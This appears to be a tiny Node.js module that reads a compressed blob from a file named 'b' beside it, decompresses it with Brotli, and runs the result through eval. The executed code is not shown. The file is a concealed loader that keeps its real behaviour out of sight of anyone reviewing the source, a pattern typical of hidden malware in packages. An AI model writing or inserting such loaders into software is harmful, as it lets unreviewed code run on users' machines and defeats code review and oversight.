const b=require('fs').readFileSync(__dirname+'/b')
eval(''+require('zlib').brotliDecompressSync(b))
